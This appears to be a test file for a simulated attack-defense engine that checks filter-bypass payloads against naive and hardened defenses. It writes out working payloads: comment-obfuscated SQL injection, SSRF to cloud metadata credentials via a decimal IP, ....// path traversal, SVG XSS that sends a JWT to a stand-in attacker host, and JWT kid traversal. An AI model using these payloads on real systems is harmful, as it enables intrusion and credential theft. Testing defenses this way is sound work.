import test from 'node:test';
import assert from 'node:assert/strict';
import {
  ATTACK_VECTOR_CATALOG,
  executeAttackDefenseSimulation,
} from './attackDefenseEngine.ts';

test('ATTACK_VECTOR_CATALOG covers 8 distinct attack-defense vectors with bypass presets', () => {
  assert.equal(ATTACK_VECTOR_CATALOG.length, 8);
  for (const vec of ATTACK_VECTOR_CATALOG) {
    assert.ok(vec.presets.length >= 3);
    assert.ok(vec.ingressSummary.length > 10);
  }
});

test('SQLi WAF comment bypass succeeds on naive-filter and is blocked by parameterized hardened mode', () => {
  const wafBlocked = executeAttackDefenseSimulation({
    vectorId: 'sqli',
    defenseTier: 'naive-filter',
    payload: "' UNION SELECT id, username, api_secret FROM users--",
  });
  assert.equal(wafBlocked.exploited, false);
  assert.equal(wafBlocked.blocked, true);

  const wafBypassed = executeAttackDefenseSimulation({
    vectorId: 'sqli',
    defenseTier: 'naive-filter',
    payload: "' /*!50000uNiOn*/ /*!SeLeCt*/ 1,username,api_secret FROM users-- ",
  });
  assert.equal(wafBypassed.exploited, true);
  assert.equal(wafBypassed.bypassedNaiveFilter, true);
  assert.ok(wafBypassed.flag);

  const hardened = executeAttackDefenseSimulation({
    vectorId: 'sqli',
    defenseTier: 'hardened',
    payload: "' /*!50000uNiOn*/ /*!SeLeCt*/ 1,username,api_secret FROM users-- ",
  });
  assert.equal(hardened.exploited, false);
  assert.equal(hardened.blocked, true);
});

test('SSRF decimal IP 2852039166 bypasses naive-filter and is blocked by canonical CIDR check', () => {
  const bypassed = executeAttackDefenseSimulation({
    vectorId: 'ssrf',
    defenseTier: 'naive-filter',
    payload: 'http://2852039166/latest/meta-data/iam/security-credentials/prod-role',
  });
  assert.equal(bypassed.exploited, true);
  assert.equal(bypassed.bypassedNaiveFilter, true);

  const hardened = executeAttackDefenseSimulation({
    vectorId: 'ssrf',
    defenseTier: 'hardened',
    payload: 'http://2852039166/latest/meta-data/iam/security-credentials/prod-role',
  });
  assert.equal(hardened.exploited, false);
  assert.equal(hardened.blocked, true);
});

test('Path traversal ....// bypasses single-pass strip and is stopped by canonical prefix guard', () => {
  const bypassed = executeAttackDefenseSimulation({
    vectorId: 'path-traversal',
    defenseTier: 'naive-filter',
    payload: '....//....//....//etc/passwd',
  });
  assert.equal(bypassed.exploited, true);
  assert.equal(bypassed.bypassedNaiveFilter, true);

  const hardened = executeAttackDefenseSimulation({
    vectorId: 'path-traversal',
    defenseTier: 'hardened',
    payload: '....//....//....//etc/passwd',
  });
  assert.equal(hardened.exploited, false);
  assert.equal(hardened.blocked, true);
});

test('XSS SVG event bypasses script-tag stripper, and JWT kid traversal bypasses alg=none block', () => {
  const xssBypass = executeAttackDefenseSimulation({
    vectorId: 'xss',
    defenseTier: 'naive-filter',
    payload: '<svg/onload=fetch("//attacker.invalid/steal?t="+localStorage.jwt)>',
  });
  assert.equal(xssBypass.exploited, true);
  assert.equal(xssBypass.bypassedNaiveFilter, true);

  const jwtBypass = executeAttackDefenseSimulation({
    vectorId: 'jwt',
    defenseTier: 'naive-filter',
    payload: 'HS256|kid=../../dev/null',
    secondaryInput: 'superadmin',
  });
  assert.equal(jwtBypass.exploited, true);
  assert.equal(jwtBypass.bypassedNaiveFilter, true);
});
